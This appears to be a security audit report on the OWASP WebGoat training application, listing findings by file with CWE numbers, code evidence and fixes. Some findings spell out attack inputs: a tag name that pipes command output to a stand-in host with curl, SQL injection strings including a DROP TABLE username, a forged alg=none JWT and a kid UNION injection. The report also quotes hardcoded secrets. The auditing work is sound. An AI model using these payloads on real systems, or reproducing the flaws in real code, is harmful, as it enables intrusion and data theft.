
## .github/workflows/build.yml

### [MEDIUM] Unpinned third-party GitHub Actions (supply-chain / mutable tags)
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-1357
- **Evidence**:
```
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: The workflow references third-party actions by mutable version tags (`v3.0.1`, `v1.2.0`) instead of immutable commit SHAs. If an attacker compromises the action repository, or if the tag is moved to a malicious commit, the workflow will execute arbitrary attacker-controlled code on GitHub-hosted runners. Since the workflow also does not restrict `GITHUB_TOKEN` permissions, on `push` to `main` the token has default read/write repository access, allowing a compromised action to modify repository contents or exfiltrate secrets. Pin all actions to full commit SHAs and add an explicit least-privilege `permissions:` block.

## .github/workflows/release.yml

### [HIGH] Command injection via git tag name in release workflow
- **File**: `.github/workflows/release.yml:23-30`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The workflow is triggered by any tag matching `v*`. The tag name (`github.ref_name`) is user-controlled by anyone with push access to the repository. It is interpolated directly into `run` shell scripts without quoting or encoding. A crafted tag name such as `v1;curl https://evil.com/$(id)` breaks out of the intended command and executes arbitrary shell commands in the GitHub Actions runner. This gives the attacker the permissions of the workflow job (`contents: write`) and access to secrets (`DOCKERHUB_TOKEN`, `GITHUB_TOKEN`), enabling secret exfiltration, malicious release creation, and supply-chain compromise of published Docker images. The same injection is possible in the `mvn` command via the derived `WEBGOAT_MAVEN_VERSION` environment variable. Fix: pass the tag name to the shell via `env` and reference it as a quoted environment variable (e.g., `"$TAG_NAME"`), or JSON-encode it before use.

### [LOW] Actions not pinned to immutable commit SHAs
- **File**: `.github/workflows/release.yml:16`
- **CWE**: CWE-1357
- **Evidence**:
```
        - uses: actions/checkout@v7
        - uses: softprops/action-gh-release@v3
        - uses: docker/setup-qemu-action@v4.2.0
        - uses: docker/setup-buildx-action@v4
        - uses: docker/login-action@v4.7.0
        - uses: docker/build-push-action@v7.3.0
        - uses: devops-infra/action-commit-push@v1.5.0
        - uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: The workflow references third-party and official actions using mutable version tags (e.g., `@v7`, `@v3`, `@v4.2.0`). These tags can be overwritten by the action maintainer or by an attacker who compromises the action repository, causing the workflow to execute arbitrary code without any change to this file. This is a supply-chain risk for the release and build pipeline. Fix: pin every action to a full commit SHA (e.g., `actions/checkout@<full-sha>`) and use Dependabot to update the SHAs.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [CRITICAL] Use of known-vulnerable XStream version (insecure deserialization RCE)
- **File**: `pom.xml:112`
- **CWE**: CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
```
- **Explanation**: XStream 1.4.5 is affected by multiple unauthenticated deserialization vulnerabilities (e.g., CVE-2013-7285) that allow remote code execution via crafted XML. The dependency is directly declared in this POM, so any endpoint or lesson that calls `XStream.fromXML()` on attacker-controlled input can be exploited to execute arbitrary commands on the server.

### [CRITICAL] Use of known-vulnerable Commons Collections version (deserialization gadget chain)
- **File**: `pom.xml:71`
- **CWE**: CWE-502
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: Commons Collections 3.2.1 contains the `InvokerTransformer` gadget chain (CVE-2015-7501), which is a well-known enabler for Java deserialization RCE. The parent POM pins this vulnerable version for all modules; any module that deserializes untrusted Java objects can be exploited for arbitrary command execution.

### [HIGH] Use of known-vulnerable JJWT version (JWT signature verification bypass)
- **File**: `pom.xml:80`
- **CWE**: CWE-347
- **Evidence**:
```
<jjwt.version>0.9.1</jjwt.version>
```
- **Explanation**: JJWT 0.9.1 is vulnerable to JWT signature verification bypass (CVE-2018-1000533). The parser does not enforce that the `alg` header matches the expected algorithm, allowing an attacker to forge tokens using `alg=none` or HMAC with a public key. If this library is used to validate authentication tokens, an attacker can bypass authentication.

### [LOW] Insecure default configuration: TLS disabled
- **File**: `pom.xml:105`
- **CWE**: CWE-319
- **Evidence**:
```
<webgoat.sslenabled>false</webgoat.sslenabled>
```
- **Explanation**: The application is configured to run with TLS disabled by default, so credentials and session cookies are transmitted in cleartext over HTTP. A network-level attacker can sniff authentication material and session tokens, leading to account takeover or session hijacking.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure deserialization leading to OS command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-76`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();

  // do something with the data
  log.info("restoring task: {}", taskName);
  log.info("restoring time: {}", requestedExecutionTime);

  if (requestedExecutionTime != null
      && (requestedExecutionTime.isBefore(LocalDateTime.now().minusMinutes(10))
          || requestedExecutionTime.isAfter(LocalDateTime.now()))) {
    // do nothing is the time is not within 10 minutes after the object has been created
    log.debug(this.toString());
    throw new IllegalArgumentException("outdated");
  }

  // condition is here to prevent you from destroying the goat altogether
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
      BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
      String line = null;
      while ((line = in.readLine()) != null) {
        log.info(line);
      }
    } catch (IOException e) {
      log.error("IO Exception", e);
    }
  }
}
```
- **Explanation**: An attacker who can supply a serialized `VulnerableTaskHolder` to any `ObjectInputStream.readObject()` call fully controls `taskAction` and `requestedExecutionTime`. The time-based guard is trivially bypassed by setting `requestedExecutionTime` to `null`, which skips the validation. The remaining constraints are only that `taskAction` starts with `"sleep"` or `"ping"` and is shorter than 22 characters. This still allows the attacker to execute OS processes such as `sleep 100000` (denial of service) or `ping -c 1 <attacker-ip>` (network reconnaissance/exfiltration). Because `readObject` performs a dangerous side effect based on deserialized data, this class is an insecure-deserialization gadget that can be exploited wherever untrusted Java serialized data is accepted. The application should not execute commands during deserialization; it should use an allowlist (`ObjectInputFilter`), avoid native Java serialization of untrusted data, and validate/restrict any command execution.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Spring Security’s CSRF token protection is disabled for the entire application. Because session-based authentication is used, an attacker can trick an authenticated victim into submitting forged state-changing requests (e.g., changing profile data, submitting lesson answers, or invoking administrative actions) from an attacker-controlled page. The browser automatically includes the victim’s session cookie, so the request is accepted as legitimate.

### [HIGH] Plaintext password encoding with NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The application uses `NoOpPasswordEncoder`, meaning passwords are stored and compared in plaintext. An attacker who obtains the user database, backups, or log output can directly read all credentials. This also enables credential stuffing and password reuse attacks against users.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: All Spring Boot Actuator endpoints are publicly accessible. Depending on which actuator endpoints are enabled, an unauthenticated attacker may be able to read sensitive configuration, environment variables, internal beans, mappings, metrics, or even trigger shutdown/logging changes. This is an improper access control weakness that can lead to information disclosure or further compromise.

### [LOW] Security headers globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: All Spring Security response headers are disabled, including `X-Frame-Options`, `X-Content-Type-Options`, and other protective headers. This makes the application more susceptible to clickjacking and MIME-sniffing attacks, and weakens the overall defense-in-depth posture.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing authorization in DELETE /mail allows any user to delete all mailboxes
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862
- **Evidence**:
```
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
    mailboxRepository.deleteAll();
}
```
- **Explanation**: The `DELETE /mail` endpoint does not take the current `Authentication` and performs no ownership or role check. Any authenticated user (and potentially an anonymous caller if the route is not protected by Spring Security) can send a `DELETE` request and wipe the mailbox entries of every user. This is a broken access control issue resulting in global data loss / denial of service for the mailbox feature.

### [MEDIUM] Missing authorization and input validation in POST /mail allows mailbox forgery
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
}
```
- **Explanation**: The `POST /mail` endpoint accepts an arbitrary `Email` object from the request body without verifying that the authenticated user is the recipient or that the sender field is controlled by the server. An attacker can create forged emails in any user’s mailbox, impersonating any sender. If the `Email` entity exposes an `id` field during deserialization, this also enables mass assignment to overwrite existing mailbox records. This compromises mailbox integrity and can be used for phishing or stored content injection if the mailbox view renders the content unsafely.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [CRITICAL] SQL injection in schema creation via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a SQL DDL statement without parameterization or escaping. During registration, `addUser` calls `createLessonsForUser` with the attacker-controlled username. A username such as `x" AUTHORIZATION DBA; DROP TABLE users; --` closes the quoted identifier and appends arbitrary SQL, allowing an attacker to execute arbitrary statements against the database, leading to data loss, data modification, or full database compromise.

### [HIGH] Account takeover by re-registering an existing username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:46-47`
- **CWE**: CWE-620
- **Evidence**:
```
var userAlreadyExists = userRepository.existsByUsername(username);
var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
- **Explanation**: `addUser` saves a new `WebGoatUser` even when the username already exists. The `userAlreadyExists` check only controls whether lesson/tracker initialization is performed; it does not prevent the password update. If this method is reachable from public registration, an attacker can supply an existing victim's username and a password of their choice, overwriting the victim's password and taking over their account.

### [MEDIUM] Plaintext password storage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```
userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: Passwords are stored as-is because WebGoat uses `NoOpPasswordEncoder`, as noted in the comment. This means credentials are kept in plaintext in the database. An attacker who obtains database access, backups, or logs can read all user passwords directly. Passwords should be stored using a strong, salted one-way hash.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass in security-question verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
}
```
- **Explanation**: The method only verifies the values of the submitted answers if the corresponding keys `secQuestion0` or `secQuestion1` are present. It never requires both security questions to actually be submitted. Because the only mandatory check is that the map has exactly two entries, an attacker can submit two arbitrary key/value pairs (e.g. `foo=bar&baz=qux`) and `verifyAccount` will return `true`. Additionally, the `userId` parameter is completely ignored, so the verification is not bound to the account being accessed. This allows an attacker to bypass the security-question authentication step and potentially take over any account relying on this verification logic.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in authentication query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
```
- **Explanation**: Although `PreparedStatement` is used, the SQL query is built via string concatenation instead of bind parameters. The `username_login` parameter is constrained to `"Larry"`, but `password_login` is fully attacker-controlled and is concatenated directly into the SQL statement. An attacker can submit a password such as `' OR '1'='1` to alter the query to:
```sql
select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1'
```
This makes the `WHERE` clause always true, causing `resultSet.next()` to succeed and returning the challenge flag. This is a classic authentication bypass via SQL injection.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java



## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [HIGH] Use of broken MD5 hash for secret verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39-42`
- **CWE**: CWE-327
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: MD5 is a cryptographically broken and fast hashing algorithm. The endpoint exposes the MD5 hash to the client, and the secret is chosen from a tiny hardcoded list. An attacker can trivially compute MD5 of all candidate secrets and match the returned hash, then submit the recovered values to `POST /crypto/hashing` to bypass the assignment. In a real application, this would allow offline brute-force or rainbow-table recovery of any MD5-hashed secret.

### [HIGH] Hardcoded low-entropy secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The secrets used for verification are embedded in the source code and are common dictionary values. Anyone with source access, or even just knowledge of common passwords, can guess the secret. Because the server stores the chosen secret in the session and exposes only its hash, an attacker can hash all five known candidates and compare them to the returned hash to recover the correct answers. This is a hardcoded credential/secret weakness that allows trivial bypass of the intended control.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [CRITICAL] Private Key Disclosure in HTTP Response
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:49`
- **CWE**: CWE-200
- **Evidence**:
```
@RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getPrivateKey(HttpServletRequest request)
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {
  String privateKey = (String) request.getSession().getAttribute("privateKeyString");
  if (privateKey == null) {
    KeyPair keyPair = CryptoUtil.generateKeyPair();
    privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
    request.getSession().setAttribute("privateKeyString", privateKey);
    request.getSession().setAttribute("keyPair", keyPair);
  }
  return privateKey;
}
```
- **Explanation**: The endpoint returns the RSA private key in PEM format directly to the caller. An attacker who can access the application, steal a session, or read the response via XSS/malicious client-side code obtains the private key. With the private key, the attacker can forge signatures and decrypt data intended for the corresponding public key. Private keys must never be sent to clients; they should remain server-side and be protected as highly sensitive material.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure Deserialization of User-Controlled Data (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is Base64-decoded and passed directly to `ObjectInputStream.readObject()` with no deserialization filter, class allowlist, or integrity check. An attacker can submit a crafted serialized Java object whose `readObject()` or `readResolve()` method executes arbitrary code during deserialization, before the `instanceof VulnerableTaskHolder` check is reached. This enables remote code execution on the server using any gadget chain available on the classpath. The subsequent type check and timing logic do not mitigate the vulnerability because the malicious object is already deserialized and executed.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [CRITICAL] Predictable Session Identifier Generation Enables Session Hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25,29-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
...
if (StringUtils.isNotEmpty(authentication.getId())
        && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: Session identifiers are generated from a sequential, static `long` counter combined with the current epoch millisecond. `Random` is not cryptographically secure, and the counter is trivially predictable once a single session ID is observed. Because `authenticate()` marks any ID present in `sessions` as fully authenticated, an attacker can enumerate or predict valid session IDs and impersonate another user’s session. This leads directly to session hijacking and authentication bypass.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Broken Object Level Authorization (IDOR) allows editing any user’s profile
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:45-58`
- **CWE**: CWE-639
- **Evidence**:
```java
String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
// this is where it starts ... accepting the user submitted ID and assuming it will be the same
// as the logged in userId and not checking for proper authorization
UserProfile currentUserProfile = new UserProfile(userId);
if (userSubmittedProfile.getUserId() != null
    && !userSubmittedProfile.getUserId().equals(authUserId)) {
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts a user-controlled `userId` path variable and uses it to construct and modify a profile without verifying that the authenticated user is authorized to edit that profile. The only check compares the JSON body’s `userId` to the authenticated user’s ID, and it specifically allows modification when they differ. An attacker can change the path variable to another user’s ID and submit a crafted JSON body with a different `userId`, causing the application to modify the victim’s profile. Because the attacker can also set `role` to an arbitrary value, this can lead to privilege escalation if the role is later used for authorization decisions.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) in profile lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49-55`
- **CWE**: CWE-639
- **Evidence**:
```java
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
  }
}
```
- **Explanation**: The endpoint accepts a user-controlled `userId` path parameter and returns the corresponding profile without verifying that the authenticated session user is authorized to access that profile. The only check is that the requested ID differs from the authenticated user’s ID, which is exactly the condition an attacker would satisfy. An authenticated user can therefore enumerate or guess other user IDs (e.g., `2342388`) and retrieve another user’s profile data, exposing sensitive personal information. The missing horizontal access control check makes this a classic IDOR vulnerability.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] Hardcoded credentials and JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
...
.signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
```
- **Explanation**: The Jerry account password and the JWT HMAC signing key are embedded in the source code. Anyone with access to the source or a decompiled class can log in as Jerry and, more importantly, forge valid JWTs for any user (e.g. Tom). This defeats authentication on `/JWT/refresh/checkout` and `/JWT/refresh/newToken`.

### [HIGH] JWT signature verification bypass via `alg=none`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91-96`
- **CWE**: CWE-347
- **Evidence**:
```
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
Claims claims = (Claims) jwt.getBody();
String user = (String) claims.get("user");
if ("Tom".equals(user)) {
    if ("none".equals(jwt.getHeader().get("alg"))) {
        return ok(success(this).feedback("jwt-refresh-alg-none").build());
    }
```
- **Explanation**: The parser is not configured to reject unsigned tokens, and the endpoint explicitly accepts a token whose header declares `"alg":"none"`. An attacker can craft a token with header `{"alg":"none","typ":"JWT"}`, body `{"user":"Tom"}`, and an empty signature. The endpoint treats this as a successful Tom authentication, bypassing JWT signature verification.

### [MEDIUM] Refresh tokens generated with a non-cryptographic random generator
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-330
- **Evidence**:
```
String refreshToken = RandomStringUtils.randomAlphabetic(20);
validRefreshTokens.add(refreshToken);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic()` is backed by `java.util.Random`, not `SecureRandom`. Refresh tokens are security-sensitive bearer credentials. If an attacker can observe one or more generated tokens, the PRNG state may be recoverable, allowing the attacker to predict or forge future refresh tokens and obtain unauthorized access tokens.

### [MEDIUM] Access tokens have no expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69-74`
- **CWE**: CWE-613
- **Evidence**:
```
String token =
    Jwts.builder()
        .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The generated JWT contains no `exp` claim, so access tokens never expire. A stolen or leaked access token remains valid indefinitely, increasing the impact of token theft. The `setIssuedAt` call also uses an incorrect time unit, but the core issue is the missing expiration.

### [MEDIUM] Refresh token is not bound to a user
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:120-133`
- **CWE**: CWE-384
- **Evidence**:
```
Jwt<Header, Claims> jwt =
    Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
user = (String) jwt.getBody().get("user");
refreshToken = (String) json.get("refresh_token");
} catch (ExpiredJwtException e) {
    user = (String) e.getClaims().get("user");
    refreshToken = (String) json.get("refresh_token");
}
...
} else if (validRefreshTokens.contains(refreshToken)) {
    validRefreshTokens.remove(refreshToken);
    return ok(createNewTokens(user));
}
```
- **Explanation**: The refresh token is stored only as an opaque string in `validRefreshTokens`; it is not associated with the user named in the JWT. The `newToken` endpoint takes the user from the (possibly expired or forged) access token and accepts any refresh token present in the list. An attacker who obtains a single valid refresh token can combine it with a forged/expired token for another user to mint access tokens for that user.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded weak JWT signing secret enables token forgery and authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
...
.signWith(SignatureAlgorithm.HS256, JWT_SECRET)
...
Jwt jwt = Jwts.parser().setSigningKey(JWT_SECRET).parseClaimsJws(token);
```
- **Explanation**: The JWT HMAC signing key is hardcoded in the source code and is selected from a small list of five dictionary words. An attacker can read the source or obtain a sample token from `/JWT/secret/gettoken`, then trivially brute-force the secret by testing the five known words (or by dictionary attack). With the recovered secret, the attacker can forge a valid JWT containing the required claims (`iss`, `iat`, `exp`, `aud`, `sub`, `username`, `Email`, `Role`) and set `username` to `WebGoat`, thereby bypassing the authentication check in `/JWT/secret` and gaining unauthorized access. This is a concrete cryptographic-key management weakness, even if intentionally present as a lesson.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT Signing Secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-321
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC secret used to sign and verify all JWTs is embedded in the source code and base64-decodes to the known value `victory`. An attacker can forge arbitrary JWTs with any `user` and `admin` claims. For example, a token containing `admin=true` is accepted by `resetVotes`, allowing an attacker to reset all votes; the same secret also allows impersonating any user in the vote and view endpoints. This is a complete authentication bypass for the JWT-protected functionality.

### [HIGH] Login Endpoint Issues Authenticated Tokens Without Credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:109`
- **CWE**: CWE-287
- **Evidence**:
```
@GetMapping("/JWT/votings/login")
public void login(@RequestParam("user") String user, HttpServletResponse response) {
  if (validUsers.contains(user)) {
    Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
    claims.put("admin", "false");
    claims.put("user", user);
    String token =
        Jwts.builder()
            .setClaims(claims)
            .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
            .compact();
    Cookie cookie = new Cookie("access_token", token);
    response.addCookie(cookie);
```
- **Explanation**: The login endpoint accepts only a `user` query parameter and performs no password or other identity verification. Any unauthenticated attacker can call `/JWT/votings/login?user=Tom` and receive a valid JWT for Tom, which is then accepted by the vote and vote-view endpoints. This is a broken authentication boundary.

### [MEDIUM] Substring Username Check Bypasses User Allowlist
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```
private static String validUsers = "TomJerrySylvester";
...
if (validUsers.contains(user)) {
```
- **Explanation**: `String.contains` performs substring matching, not an exact allowlist check. Values such as `T`, `om`, `erry`, or even the empty string are considered valid users. This allows an attacker to obtain a token for an arbitrary substring and be treated as a valid user in `getVotes` and `vote`, bypassing the intended user authorization check and gaining access to user-level views and voting functionality.

### [LOW] Sensitive Authentication Cookie Missing Security Attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is used as a bearer credential for authenticated endpoints, but it is created without `HttpOnly`, `Secure`, or `SameSite` attributes. If any XSS exists in the application, the token can be stolen via JavaScript; without `Secure`, it may be transmitted over plain HTTP; without `SameSite`, it may be sent in cross-site requests, enabling CSRF-style abuse. This is an insecure cookie configuration weakness.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header enables authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
ResultSet rs =
    connection
        .createStatement()
        .executeQuery(
            "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value from the attacker-controlled JWT header is concatenated directly into a SQL query. An attacker can set `kid` to something like `' UNION SELECT '<base64-of-known-secret>' --` so the resolver returns a known HMAC key. The attacker can then sign a forged JWT with `username=Tom` and the `/JWT/kid/delete` endpoint will accept it, bypassing the intended access control. The query must be parameterized with a `PreparedStatement`.

### [LOW] Database error details disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:81`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (SQLException e) {
  errorMessage[0] = e.getMessage();
}
...
if (errorMessage[0] != null) {
  return failed(this).output(errorMessage[0]).build();
}
```
- **Explanation**: If the SQL query throws an exception, the raw `SQLException` message is returned in the HTTP response. An attacker can deliberately trigger this via the SQL injection to obtain database schema, table/column names, and query details, making further exploitation easier. Exception details should be logged server-side and a generic error returned to the client.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [HIGH] Insertion of Sensitive Information into Log File (Admin password logged in Base64)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
